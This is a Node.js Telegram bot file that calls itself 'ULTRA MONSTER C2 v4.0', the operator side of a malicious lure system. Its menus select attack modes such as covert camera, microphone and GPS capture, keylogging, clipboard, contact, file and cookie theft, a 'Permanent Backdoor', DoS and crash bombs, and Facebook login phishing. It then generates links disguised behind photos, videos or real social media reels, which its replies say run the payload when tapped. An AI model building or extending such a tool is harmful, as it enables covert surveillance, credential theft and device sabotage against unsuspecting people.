// language: JavaScript, file: api/bot.js, runtime: Node 18+ / Telegraf v4
// ULTRA MONSTER v4.0 — reel setter with photo/video/social + 5 link types
const { Telegraf, Markup } = require('telegraf');

const BOT_TOKEN = process.env.BOT_TOKEN;
const ADMIN_CHAT_ID = process.env.ADMIN_CHAT_ID;
const DOMAIN = process.env.DOMAIN || 'https://ultra-monster.vercel.app';
const WEBHOOK_URL = `${DOMAIN}/api/bot`;

const bot = new Telegraf(BOT_TOKEN);
const userStates = {};
const pendingMedia = {};
const pendingReel = {};

let _webhookSet = false;
async function ensureWebhook() {
  if (_webhookSet) return;
  _webhookSet = true;
  try {
    const info = await bot.telegram.getWebhookInfo();
    if (info.url !== WEBHOOK_URL) {
      await bot.telegram.setWebhook(WEBHOOK_URL, { drop_pending_updates: false });
    }
  } catch (e) { console.error('webhook err:', e.message); }
}

// ============================================================
// GLOBAL MEDIA STORAGE
// ============================================================
let GLOBAL_PHOTO = null;   // { url, fileId }
let GLOBAL_VIDEO = null;   // { url, fileId }
let GLOBAL_SOCIAL = { url: 'https://www.facebook.com/reel/1549284960354872', platform: 'facebook' };
let GLOBAL_FB_PHISH = null; // { url }

const MODE_SOCIAL_MAP = {};

const SHORT_MODE = {
  cf: 'cam_front', cb: 'cam_back',
  vf: 'vid_front_5', vb: 'vid_back_5',
  mi: 'mic_10', gp: 'loc_gps',
  ga: 'gallery', sc: 'screen',
  sr: 'screenrec_60', kl: 'keylog',
  cl: 'clipboard', nw: 'network',
  ba: 'battery', fu: 'fakeupdate',
  mf: 'massfile', ph: 'phish',
  pa: 'panic', vo: 'volume',
  df: 'deface', ct: 'contact',
  nt: 'notif', ds: 'dos',
  fs: 'fs', kp: 'king_persist',
  ka: 'king_auto', kb: 'king_bypass',
  se: 'silent_exfil', ss: 'silent_stealth',
  oc: 'override_crash', os: 'override_siren',
  ov: 'override_volmax', oz: 'override_freeze',
  ox: 'override_combo', op: 'override_persist',
  cpu: 'cpucheck_6', fp: 'fb_phish',
};
const REVERSE_MODE = {};
for (const k in SHORT_MODE) REVERSE_MODE[SHORT_MODE[k]] = k;

const MODE_FRIENDLY = {
  cam_front: '📸 Front Cam', cam_back: '📸 Back Cam',
  vid_front_5: '🎥 Front Video (5s)', vid_back_5: '🎥 Back Video (5s)',
  mic_10: '🎤 Mic (10s)', loc_gps: '📍 GPS',
  gallery: '📁 Gallery', screen: '🖥️ Live Screen',
  screenrec_60: '🎥 BG Screen Rec', keylog: '⌨️ Keylogger',
  clipboard: '📋 Clipboard', network: '📶 Network Info',
  battery: '🔋 Battery Drain', fakeupdate: '💣 Fake Update',
  massfile: '📂 Mass File', phish: '🕵️ Phish Page',
  panic: '🚨 Panic', volume: '🔊 GPU Bomb',
  deface: '🎭 Deface', contact: '📇 Contact Grab',
  notif: '🔔 Push Notif', dos: '🛑 DoS',
  fs: '🔄 Screen Lock', king_persist: '👑 KING Persist',
  king_auto: '📸 Auto-Cam', king_bypass: '🔓 Bypass',
  silent_exfil: '💎 Silent Exfil', silent_stealth: '🕵️ Stealth',
  override_crash: '💥 Crash', override_siren: '🔊 Siren',
  override_volmax: '⚡ Vol Overdrive', override_freeze: '🌀 Freeze',
  override_combo: '🔥 MEGA Combo', override_persist: '💀 Persist',
  cpucheck_6: '⚙️ CPU Stress', fb_phish: '🛡️ FB Phish',
};

function detectPlatform(url) {
  if (!url) return 'other';
  const s = String(url).toLowerCase();
  if (/facebook\.com|fb\.watch|fb\.me/.test(s)) return 'facebook';
  if (/instagram\.com|instagr\.am/.test(s)) return 'instagram';
  if (/youtube\.com|youtu\.be/.test(s)) return 'youtube';
  if (/tiktok\.com/.test(s)) return 'tiktok';
  return 'other';
}

function encodeSocialToken(url, platform) {
  platform = platform || detectPlatform(url);
  const s = String(url).trim();
  if (platform === 'facebook') {
    const m = s.match(/(?:reel|videos?)\/(\d{6,})/) || s.match(/[?&]v=(\d{6,})/) || s.match(/fb\.watch\/([A-Za-z0-9]+)/) || s.match(/(\d{10,})/);
    if (m) return 'F' + m[1];
  }
  if (platform === 'instagram') {
    const m = s.match(/instagram\.com\/(?:reel|p|tv)\/([A-Za-z0-9_-]+)/) || s.match(/instagr\.am\/(?:reel|p|tv)\/([A-Za-z0-9_-]+)/);
    if (m) return 'I' + m[1];
  }
  if (platform === 'youtube') {
    const m = s.match(/[?&]v=([A-Za-z0-9_-]{6,})/) || s.match(/youtu\.be\/([A-Za-z0-9_-]{6,})/) || s.match(/shorts\/([A-Za-z0-9_-]{6,})/) || s.match(/embed\/([A-Za-z0-9_-]{6,})/);
    if (m) return 'Y' + m[1];
  }
  if (platform === 'tiktok') {
    const m = s.match(/video\/(\d{6,})/) || s.match(/tiktok\.com\/t\/([A-Za-z0-9]+)/);
    if (m) return 'T' + m[1];
  }
  return 'B' + Buffer.from(s, 'utf8').toString('base64url');
}

function isValidSocialUrl(input) {
  if (!input) return false;
  const s = String(input).trim();
  if (/^https?:\/\/\S+$/i.test(s)) return true;
  if (/^\d{6,}$/.test(s)) return true;
  return false;
}

function modeToShort(mode) {
  if (REVERSE_MODE[mode]) return REVERSE_MODE[mode];
  const m = mode.match(/^(.+?)_(\d+)$/);
  if (m) {
    const base = m[1], dur = m[2];
    if (base === 'mic') return 'mi' + dur;
    if (base === 'vid_front') return 'vf' + dur;
    if (base === 'vid_back') return 'vb' + dur;
    if (base === 'screenrec') return 'sr' + dur;
    if (base === 'cpucheck') return 'cpu' + dur;
  }
  return mode;
}

function makeToken() { return Math.random().toString(36).substring(2, 8); }

function getSocialForMode(mode) {
  return MODE_SOCIAL_MAP[mode] || GLOBAL_SOCIAL;
}

// ============================================================
// LINK BUILDERS — five types
// ============================================================
// 1. photo_link       — target sees uploaded photo as thumbnail
// 2. video_link       — target sees uploaded video preview
// 3. social_thumb     — social reel w/ auto thumbnail
// 4. social_short     — social reel, no thumbnail
// 5. fb_phish         — instant phishing page
// ============================================================

function buildPhotoLink(token, mode) {
  const shortMode = modeToShort(mode);
  if (!GLOBAL_PHOTO) return null;
  const enc = Buffer.from(GLOBAL_PHOTO.url, 'utf8').toString('base64url');
  return `${DOMAIN}/r/P${enc}?m=${shortMode}&t=${token}&preview=1`;
}

function buildVideoLink(token, mode) {
  const shortMode = modeToShort(mode);
  if (!GLOBAL_VIDEO) return null;
  const enc = Buffer.from(GLOBAL_VIDEO.url, 'utf8').toString('base64url');
  return `${DOMAIN}/r/V${enc}?m=${shortMode}&t=${token}&preview=1`;
}

function buildSocialThumbLink(token, mode, overrideSocial) {
  const social = overrideSocial || getSocialForMode(mode);
  const shortReel = encodeSocialToken(social.url, social.platform);
  const shortMode = modeToShort(mode);
  return `${DOMAIN}/r/${shortReel}?m=${shortMode}&t=${token}&preview=1`;
}

function buildSocialShortLink(token, mode, overrideSocial) {
  const social = overrideSocial || getSocialForMode(mode);
  const shortReel = encodeSocialToken(social.url, social.platform);
  const shortMode = modeToShort(mode);
  return `${DOMAIN}/r/${shortReel}?m=${shortMode}&t=${token}`;
}

function buildFbPhishLink(token) {
  return `${DOMAIN}/r/Xfb?m=fp&t=${token}&preview=1`;
}

// ============================================================
// MENUS
// ============================================================
const menuNormal = Markup.inlineKeyboard([
  [Markup.button.callback('📸 Front Cam', 'link_cam_front'), Markup.button.callback('📸 Back Cam', 'link_cam_back')],
  [Markup.button.callback('🎥 Front Video', 'ask_vid_front'), Markup.button.callback('🎥 Back Video', 'ask_vid_back')],
  [Markup.button.callback('🎤 Record Mic', 'ask_mic'), Markup.button.callback('📍 GPS Loc', 'link_loc_gps')],
  [Markup.button.callback('📁 Gallery', 'link_gallery'), Markup.button.callback('🖥️ Live Screen', 'link_screen')],
  [Markup.button.callback('🎥 BG Screen Rec', 'ask_screenrec')],
  [Markup.button.callback('➡️ Middle Layer', 'menu_middle')]
]);

const menuMiddle = Markup.inlineKeyboard([
  [Markup.button.callback('📋 Clipboard', 'link_clipboard'), Markup.button.callback('⌨️ Keylogger', 'link_keylog')],
  [Markup.button.callback('📶 Network Info', 'link_network'), Markup.button.callback('🔋 Battery Drain', 'link_battery')],
  [Markup.button.callback('⬅️ Normal', 'menu_normal'), Markup.button.callback('➡️ Extreme Layer', 'menu_extreme')]
]);

const menuExtreme = Markup.inlineKeyboard([
  [Markup.button.callback('💣 Fake Update', 'link_fakeupdate'), Markup.button.callback('📂 Mass File Grab', 'link_massfile')],
  [Markup.button.callback('🕵️ Phish Page', 'link_phish'), Markup.button.callback('🚨 Panic Mode', 'link_panic')],
  [Markup.button.callback('🔊 GPU Bomb', 'link_volume'), Markup.button.callback('🎭 Defacement', 'link_deface')],
  [Markup.button.callback('⬅️ Middle', 'menu_middle'), Markup.button.callback('➡️ Super High', 'menu_super')]
]);

const menuSuper = Markup.inlineKeyboard([
  [Markup.button.callback('🕵️ Contact Grab', 'link_contact'), Markup.button.callback('🔔 Push Notif', 'link_notif')],
  [Markup.button.callback('🛑 DoS Attack', 'link_dos'), Markup.button.callback('🔄 Screen Lock', 'link_fs')],
  [Markup.button.callback('⬅️ Extreme', 'menu_extreme'), Markup.button.callback('➡️ KING LAYER', 'menu_king')]
]);

const menuKing = Markup.inlineKeyboard([
  [Markup.button.callback('👑 Permanent Backdoor', 'link_king_persist'), Markup.button.callback('📸 Auto-Cam', 'link_king_auto')],
  [Markup.button.callback('🔓 Permission Bypass', 'link_king_bypass')],
  [Markup.button.callback('⬅️ Back to Super', 'menu_super'), Markup.button.callback('➡️ FB PHISHING', 'menu_phish')]
]);

const menuPhish = Markup.inlineKeyboard([
  [Markup.button.callback('🎁 Free 2GB Data (FB)', 'gen_fb_phish')],
  [Markup.button.callback('⬅️ Back to KING', 'menu_king'), Markup.button.callback('➡️ SILENT LAYER', 'menu_silent')]
]);

const menuSilent = Markup.inlineKeyboard([
  [Markup.button.callback('💎 Silent Exfil', 'link_silent_exfil')],
  [Markup.button.callback('🕵️ Stealth: Cam + Mic', 'link_silent_stealth')],
  [Markup.button.callback('📂 Stealth: Mass Files', 'link_massfile')],
  [Markup.button.callback('🔐 Stealth: Cookie + IDB', 'link_override_persist')],
  [Markup.button.callback('📡 Stealth: GPS Live', 'link_loc_gps')],
  [Markup.button.callback('⬅️ PHISHING', 'menu_phish'), Markup.button.callback('➡️ OVERRIDE', 'menu_override')]
]);

const menuOverride = Markup.inlineKeyboard([
  [Markup.button.callback('💥 MEGA Crash Bomb', 'link_override_crash')],
  [Markup.button.callback('💀 Persistence Bomb', 'link_override_persist')],
  [Markup.button.callback('🔊 GPU Bomb', 'link_volume')],
  [Markup.button.callback('⚡ Volume Overdrive', 'link_override_volmax')],
  [Markup.button.callback('🌀 Freeze + Vibrate', 'link_override_freeze')],
  [Markup.button.callback('⚙️ CPU Stress', 'ask_cpucheck')],
  [Markup.button.callback('🔥 MEGA Combo', 'link_override_combo')],
  [Markup.button.callback('⬅️ SILENT', 'menu_silent'), Markup.button.callback('🎬 REEL SETTER', 'menu_reelset')]
]);

// ============================================================
// REEL SETTER LAYER (NEW)
// ============================================================
function buildReelSetterMenu() {
  const photoStatus = GLOBAL_PHOTO ? '✅' : '❌';
  const videoStatus = GLOBAL_VIDEO ? '✅' : '❌';
  const socialStatus = GLOBAL_SOCIAL ? '✅' : '❌';
  return Markup.inlineKeyboard([
    [Markup.button.callback(`${photoStatus} 📷 Set Photo`, 'rs_photo')],
    [Markup.button.callback(`${videoStatus} 🎥 Set Video`, 'rs_video')],
    [Markup.button.callback(`${socialStatus} 🌐 Set Social Link`, 'rs_social')],
    [Markup.button.callback('📋 View current media', 'rs_view')],
    [Markup.button.callback('🧹 Clear all media', 'rs_clear')],
    [Markup.button.callback('⬅️ Back to OVERRIDE', 'menu_override')],
  ]);
}

const platformMenu = (sessionId) => Markup.inlineKeyboard([
  [Markup.button.callback('📘 Facebook', `plat_facebook|${sessionId}`), Markup.button.callback('📷 Instagram', `plat_instagram|${sessionId}`)],
  [Markup.button.callback('▶️ YouTube', `plat_youtube|${sessionId}`), Markup.button.callback('🎵 TikTok', `plat_tiktok|${sessionId}`)],
  [Markup.button.callback('🌐 Other', `plat_other|${sessionId}`)],
  [Markup.button.callback('❌ Cancel', `plat_cancel|${sessionId}`)],
]);

const thumbMenu = (sessionId) => Markup.inlineKeyboard([
  [Markup.button.callback('🖼 Auto Thumbnail (from source)', `thumb_auto|${sessionId}`)],
  [Markup.button.callback('🖼 Upload Custom Thumbnail', `thumb_upload|${sessionId}`)],
  [Markup.button.callback('✂️ No Thumbnail (short link)', `thumb_none|${sessionId}`)],
]);

const linkTypeMenu = (mode) => Markup.inlineKeyboard([
  [Markup.button.callback('📷 Photo Link', `gen_photo|${mode}`)],
  [Markup.button.callback('🎥 Video Link', `gen_video|${mode}`)],
  [Markup.button.callback('🖼 Social + Thumbnail', `gen_social_thumb|${mode}`)],
  [Markup.button.callback('✂️ Social Short', `gen_social_short|${mode}`)],
  [Markup.button.callback('🎯 FB Phish (single link)', `gen_fb_phish|${mode}`)],
]);

// ============================================================
// HANDLERS
// ============================================================
bot.start((ctx) => {
  const photoLine = GLOBAL_PHOTO ? '✅ Set' : '❌ Not set';
  const videoLine = GLOBAL_VIDEO ? '✅ Set' : '❌ Not set';
  const socialLine = GLOBAL_SOCIAL ? `✅ ${GLOBAL_SOCIAL.platform}` : '❌ Not set';
  ctx.reply(
    '🎯 *ULTRA MONSTER C2 v4.0*\n\n' +
    `📷 Photo: ${photoLine}\n` +
    `🎥 Video: ${videoLine}\n` +
    `🌐 Social: ${socialLine}\n\n` +
    'নিচের menu থেকে mode বেছে নাও, অথবা REEL SETTER এ গিয়ে media set করো:',
    { parse_mode: 'Markdown', ...menuNormal }
  );
});

bot.on('callback_query', async (ctx) => {
  const action = ctx.callbackQuery.data;
  const chatId = ctx.chat.id;

  // -------- LAYER NAVIGATION --------
  if (action === 'menu_normal')   { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('🎯 *Normal Layer*', { parse_mode: 'Markdown', ...menuNormal }).catch(()=>{}); }
  if (action === 'menu_middle')   { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('⚠️ *Middle Layer*', { parse_mode: 'Markdown', ...menuMiddle }).catch(()=>{}); }
  if (action === 'menu_extreme')  { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('☠️ *Extreme Layer*', { parse_mode: 'Markdown', ...menuExtreme }).catch(()=>{}); }
  if (action === 'menu_super')    { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('🔥 *Super High Layer*', { parse_mode: 'Markdown', ...menuSuper }).catch(()=>{}); }
  if (action === 'menu_king')     { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('👑 *KING LAYER*', { parse_mode: 'Markdown', ...menuKing }).catch(()=>{}); }
  if (action === 'menu_phish')    { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('🛡️ *FB PHISHING*', { parse_mode: 'Markdown', ...menuPhish }).catch(()=>{}); }
  if (action === 'menu_silent')   { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('💎 *SILENT LAYER*', { parse_mode: 'Markdown', ...menuSilent }).catch(()=>{}); }
  if (action === 'menu_override') { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('💀 *OVERRIDE LAYER*', { parse_mode: 'Markdown', ...menuOverride }).catch(()=>{}); }

  // -------- REEL SETTER LAYER --------
  if (action === 'menu_reelset') {
    await ctx.answerCbQuery().catch(()=>{});
    return ctx.editMessageText(
      '🎬 *REEL SETTER LAYER*\n\n' +
      `📷 Photo: ${GLOBAL_PHOTO ? GLOBAL_PHOTO.url.slice(0, 60) + '...' : '_(not set)_'}\n` +
      `🎥 Video: ${GLOBAL_VIDEO ? GLOBAL_VIDEO.url.slice(0, 60) + '...' : '_(not set)_'}\n` +
      `🌐 Social: ${GLOBAL_SOCIAL ? GLOBAL_SOCIAL.platform + ' — ' + GLOBAL_SOCIAL.url.slice(0, 60) : '_(not set)_'}\n\n` +
      'Media set করার পর যেকোনো mode এ ক্লিক করলে link generate হবে।',
      { parse_mode: 'Markdown', ...buildReelSetterMenu() }
    ).catch(()=>{});
  }

  if (action === 'rs_photo') {
    await ctx.answerCbQuery().catch(()=>{});
    userStates[chatId] = 'rs_await_photo';
    return ctx.reply('📷 *Photo Set*\n\nএখন ছবি পাঠাও (photo হিসেবে পাঠাও, file নয়):', { parse_mode: 'Markdown' });
  }

  if (action === 'rs_video') {
    await ctx.answerCbQuery().catch(()=>{});
    userStates[chatId] = 'rs_await_video';
    return ctx.reply('🎥 *Video Set*\n\nএখন video পাঠাও (video হিসেবে পাঠাও, file নয়):\n\n_Telegram video limit: 50MB_', { parse_mode: 'Markdown' });
  }

  if (action === 'rs_social') {
    await ctx.answerCbQuery().catch(()=>{});
    userStates[chatId] = 'rs_await_social';
    return ctx.reply(
      '🌐 *Social Link Set*\n\n' +
      'যেকোনো platform এর reel/video link পাঠাও:\n\n' +
      '• `https://www.facebook.com/reel/123...`\n' +
      '• `https://www.instagram.com/reel/ABC...`\n' +
      '• `https://youtu.be/XYZ...`\n' +
      '• `https://www.tiktok.com/@user/video/123...`\n' +
      '• যেকোনো http(s) link',
      { parse_mode: 'Markdown' }
    );
  }

  if (action === 'rs_view') {
    await ctx.answerCbQuery().catch(()=>{});
    const lines = ['📋 *Current Media*', ''];
    lines.push(`📷 Photo: ${GLOBAL_PHOTO ? '`' + GLOBAL_PHOTO.url + '`' : '_(not set)_'}`);
    lines.push(`🎥 Video: ${GLOBAL_VIDEO ? '`' + GLOBAL_VIDEO.url + '`' : '_(not set)_'}`);
    lines.push(`🌐 Social: ${GLOBAL_SOCIAL ? '`' + GLOBAL_SOCIAL.platform + '` — ' + GLOBAL_SOCIAL.url : '_(not set)_'}`);
    lines.push(`🎯 FB Phish: ${GLOBAL_FB_PHISH ? '`' + GLOBAL_FB_PHISH.url + '`' : '_(uses default)_'}`);
    lines.push('');
    lines.push(`📦 Mode overrides: \`${Object.keys(MODE_SOCIAL_MAP).length}\``);
    return ctx.reply(lines.join('\n'), { parse_mode: 'Markdown' });
  }

  if (action === 'rs_clear') {
    GLOBAL_PHOTO = null;
    GLOBAL_VIDEO = null;
    GLOBAL_FB_PHISH = null;
    for (const k of Object.keys(MODE_SOCIAL_MAP)) delete MODE_SOCIAL_MAP[k];
    await ctx.answerCbQuery('✅ All media cleared', { show_alert: true });
    return ctx.editMessageText(
      '🎬 *REEL SETTER LAYER*\n\n_All media cleared._',
      { parse_mode: 'Markdown', ...buildReelSetterMenu() }
    ).catch(()=>{});
  }

  // -------- PLATFORM CONFIRM --------
  if (action.startsWith('plat_')) {
    const parts = action.split('|');
    const platformKey = parts[0].replace('plat_', '');
    const sessionId = parts[1];
    const pending = pendingReel[sessionId];

    if (platformKey === 'cancel') {
      delete pendingReel[sessionId];
      delete userStates[chatId];
      await ctx.answerCbQuery().catch(()=>{});
      return ctx.editMessageText('❌ Cancelled.', ...buildReelSetterMenu()).catch(()=>{});
    }
    if (!pending) {
      return ctx.answerCbQuery('❌ session expired, reel আবার পাঠাও', { show_alert: true });
    }
    GLOBAL_SOCIAL = { url: pending.url, platform: platformKey };
    pendingReel[sessionId] = { ...pending, platform: platformKey };
    await ctx.answerCbQuery().catch(()=>{});
    return ctx.editMessageText(
      `✅ *Social saved*\n\n📘 Platform: \`${platformKey}\`\n🔗 URL: ${pending.url}\n\n` +
      'Thumbnail handling বেছে নাও (শুধু social mode এ applies):',
      { parse_mode: 'Markdown', ...thumbMenu(sessionId) }
    ).catch(()=>{});
  }

  // -------- THUMBNAIL CONFIRM --------
  if (action.startsWith('thumb_')) {
    const parts = action.split('|');
    const choice = parts[0].replace('thumb_', '');
    const sessionId = parts[1];

    if (choice === 'upload') {
      delete userStates[chatId];
      userStates[chatId] = 'rs_await_thumb_upload';
      pendingMedia.thumbSession = sessionId;
      await ctx.answerCbQuery().catch(()=>{});
      return ctx.reply('🖼 *Custom Thumbnail*\n\nএখন ছবি পাঠাও (photo হিসেবে):', { parse_mode: 'Markdown' });
    }

    delete pendingReel[sessionId];
    delete userStates[chatId];
    await ctx.answerCbQuery().catch(()=>{});
    return ctx.editMessageText(
      `✅ *Social ready*\n\n` +
      `📘 Platform: \`${GLOBAL_SOCIAL.platform}\`\n` +
      `🔗 URL: ${GLOBAL_SOCIAL.url}\n` +
      `🖼 Thumbnail: \`${choice === 'auto' ? 'auto-scrape' : 'none (short link)'}\`\n\n` +
      `এখন যেকোনো mode এ ক্লিক করে link generate করো।`,
      { parse_mode: 'Markdown', ...buildReelSetterMenu() }
    ).catch(()=>{});
  }

  // -------- DURATION PROMPTS --------
  if (action === 'ask_vid_front') { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'vid_front'; return ctx.reply('⏳ Front Video duration (sec):'); }
  if (action === 'ask_vid_back')  { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'vid_back';  return ctx.reply('⏳ Back Video duration (sec):'); }
  if (action === 'ask_mic')       { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'mic';       return ctx.reply('⏳ Mic duration (sec):'); }
  if (action === 'ask_screenrec') { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'screenrec'; return ctx.reply('⏳ BG Screen Rec duration (sec, max 300):'); }
  if (action === 'ask_cpucheck')  { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'cpucheck';  return ctx.reply('⏳ CPU stress rounds (1-15):'); }

  // -------- LINK TYPE GENERATION --------
  if (action.startsWith('gen_')) {
    const parts = action.split('|');
    const kind = parts[0].replace('gen_', '');
    const mode = parts[1] || 'cam_front';
    const token = makeToken();
    await ctx.answerCbQuery().catch(()=>{});

    if (kind === 'photo') {
      const link = buildPhotoLink(token, mode);
      if (!link) return ctx.reply('❌ Photo set করা নেই। REEL SETTER → Set Photo থেকে ছবি পাঠাও।');
      return ctx.reply(
        `📷 *Photo Link*\n\n` +
        `Mode: \`${mode}\`\n` +
        `🖼 Photo: ${GLOBAL_PHOTO.url.slice(0, 60)}...\n\n` +
        `🔗 *Link:*\n\`${link}\`\n\n` +
        '_Photo thumbnail হিসেবে দেখাবে, tap করলে payload চলবে।_',
        { parse_mode: 'Markdown' }
      );
    }

    if (kind === 'video') {
      const link = buildVideoLink(token, mode);
      if (!link) return ctx.reply('❌ Video set করা নেই। REEL SETTER → Set Video থেকে video পাঠাও।');
      return ctx.reply(
        `🎥 *Video Link*\n\n` +
        `Mode: \`${mode}\`\n` +
        `🎬 Video: ${GLOBAL_VIDEO.url.slice(0, 60)}...\n\n` +
        `🔗 *Link:*\n\`${link}\`\n\n` +
        '_Video preview হিসেবে দেখাবে, tap করলে payload চলবে।_',
        { parse_mode: 'Markdown' }
      );
    }

    if (kind === 'social_thumb') {
      const link = buildSocialThumbLink(token, mode);
      return ctx.reply(
        `🖼 *Social + Thumbnail Link*\n\n` +
        `Mode: \`${mode}\`\n` +
        `🌐 Platform: \`${GLOBAL_SOCIAL.platform}\`\n` +
        `🔗 Source: ${GLOBAL_SOCIAL.url}\n\n` +
        `🔗 *Link:*\n\`${link}\`\n\n` +
        '_Auto-scrape করা thumbnail দেখাবে (real reel preview)।_',
        { parse_mode: 'Markdown' }
      );
    }

    if (kind === 'social_short') {
      const link = buildSocialShortLink(token, mode);
      return ctx.reply(
        `✂️ *Social Short Link*\n\n` +
        `Mode: \`${mode}\`\n` +
        `🌐 Platform: \`${GLOBAL_SOCIAL.platform}\`\n\n` +
        `🔗 *Link:*\n\`${link}\`\n\n` +
        '_Thumbnail preview ছাড়া সবচেয়ে ছোট format।_',
        { parse_mode: 'Markdown' }
      );
    }

    if (kind === 'fb_phish') {
      const link = buildFbPhishLink(token);
      return ctx.reply(
        `🎯 *FB Phish Link*\n\n` +
        `🔗 *Link:*\n\`${link}\`\n\n` +
        '_Single link — click করলে সরাসরি FB login phishing page এ redirect হবে।_',
        { parse_mode: 'Markdown' }
      );
    }
  }

  // -------- MODE CLICK → LINK TYPE MENU --------
  if (action.startsWith('link_')) {
    const mode = action.replace('link_', '');
    const friendly = MODE_FRIENDLY[mode] || mode;
    await ctx.answerCbQuery().catch(()=>{});
    return ctx.reply(
      `${friendly} (\`${mode}\`)\n\nকোন ধরনের link চাও?`,
      { parse_mode: 'Markdown', ...linkTypeMenu(mode) }
    );
  }

  ctx.answerCbQuery().catch(()=>{});
});

// -------- TEXT HANDLER (URLs, durations, uploads handled separately) --------
bot.on('text', async (ctx) => {
  const chatId = ctx.chat.id;
  const text = ctx.message.text.trim();
  const state = userStates[chatId];

  // social URL set
  if (state === 'rs_await_social') {
    if (!isValidSocialUrl(text)) {
      return ctx.reply('❌ এইটা reel link মনে হচ্ছে না। http(s):// দিয়ে শুরু হওয়া URL বা numeric ID পাঠাও।');
    }
    const autoDetected = detectPlatform(text);
    const sessionId = 'r' + Math.random().toString(36).substring(2, 8);
    pendingReel[sessionId] = { url: text, platform: autoDetected };
    userStates[chatId] = `reelset_confirm:${sessionId}`;
    return ctx.reply(
      `✅ Link ধরা পড়েছে\n\n🔗 ${text}\n\n` +
      `🤖 Auto-detected: \`${autoDetected}\`\n\n` +
      `Platform confirm করো:`,
      { parse_mode: 'Markdown', ...platformMenu(sessionId) }
    );
  }

  // duration inputs
  if (state && ['vid_front','vid_back','mic','screenrec','cpucheck'].includes(state)) {
    const sec = parseInt(text);
    if (isNaN(sec) || sec <= 0 || sec > 300) return ctx.reply('❌ Valid number 1-300.');
    const mode = state === 'mic' ? `mic_${sec}`
               : state === 'screenrec' ? `screenrec_${sec}`
               : state === 'cpucheck' ? `cpucheck_${sec}`
               : `${state}_${sec}`;
    delete userStates[chatId];
    return ctx.reply(
      `✅ Mode ready: \`${mode}\`\n\nকোন ধরনের link চাও?`,
      { parse_mode: 'Markdown', ...linkTypeMenu(mode) }
    );
  }

  // bare URL → treat as social set
  if (isValidSocialUrl(text)) {
    const platform = detectPlatform(text);
    const sessionId = 'r' + Math.random().toString(36).substring(2, 8);
    pendingReel[sessionId] = { url: text, platform };
    userStates[chatId] = `reelset_confirm:${sessionId}`;
    return ctx.reply(
      `✅ Reel ধরা পড়েছে (\`${platform}\`)\n\n${text}\n\nPlatform confirm করো:`,
      { parse_mode: 'Markdown', ...platformMenu(sessionId) }
    );
  }

  ctx.reply(
    '❓ কিছুই মিললো না।\n\n*Media set করতে:* /start → OVERRIDE → REEL SETTER\n*সরাসরি:* যেকোনো reel URL পাঠাও',
    { parse_mode: 'Markdown' }
  );
});

// -------- PHOTO HANDLER (custom uploads) --------
bot.on('photo', async (ctx) => {
  const chatId = ctx.chat.id;
  const state = userStates[chatId];

  if (state === 'rs_await_photo' || state === 'rs_await_thumb_upload') {
    const photos = ctx.message.photo;
    const largest = photos[photos.length - 1];
    const fileLink = await ctx.telegram.getFileLink(largest.file_id);

    if (state === 'rs_await_photo') {
      GLOBAL_PHOTO = { url: fileLink.href, fileId: largest.file_id };
      delete userStates[chatId];
      await ctx.reply(
        `✅ *Photo set!*\n\n🔗 ${fileLink.href.slice(0, 80)}...\n\nএখন যেকোনো mode এ ক্লিক করে "Photo Link" generate করো।`,
        { parse_mode: 'Markdown', ...buildReelSetterMenu() }
      );
      return;
    }

    if (state === 'rs_await_thumb_upload') {
      GLOBAL_PHOTO = { url: fileLink.href, fileId: largest.file_id };
      delete userStates[chatId];
      delete pendingMedia.thumbSession;
      await ctx.reply(
        `✅ *Custom thumbnail set!*\n\nএখন social link generate করলে এই thumbnail দেখাবে।`,
        { parse_mode: 'Markdown', ...buildReelSetterMenu() }
      );
      return;
    }
  }
});

// -------- VIDEO HANDLER --------
bot.on('video', async (ctx) => {
  const chatId = ctx.chat.id;
  const state = userStates[chatId];

  if (state === 'rs_await_video') {
    const video = ctx.message.video;
    const fileLink = await ctx.telegram.getFileLink(video.file_id);
    GLOBAL_VIDEO = { url: fileLink.href, fileId: video.file_id };
    delete userStates[chatId];
    await ctx.reply(
      `✅ *Video set!*\n\n🔗 ${fileLink.href.slice(0, 80)}...\n🎬 Duration: ${video.duration}s\n📦 Size: ${(video.file_size / 1024 / 1024).toFixed(1)}MB\n\nএখন যেকোনো mode এ ক্লিক করে "Video Link" generate করো।`,
      { parse_mode: 'Markdown', ...buildReelSetterMenu() }
    );
    return;
  }
});

bot.catch((err) => { console.error('Bot error:', err && err.message); });

module.exports = async (req, res) => {
  try { await ensureWebhook(); } catch (e) {}
  if (req.method === 'POST') {
    try { await bot.handleUpdate(req.body); res.status(200).send('OK'); }
    catch (e) { console.error('handleUpdate error:', e && e.message); res.status(200).send('OK'); }
  } else { res.status(200).send('Bot Running — Ultra Monster v4.0'); }
};
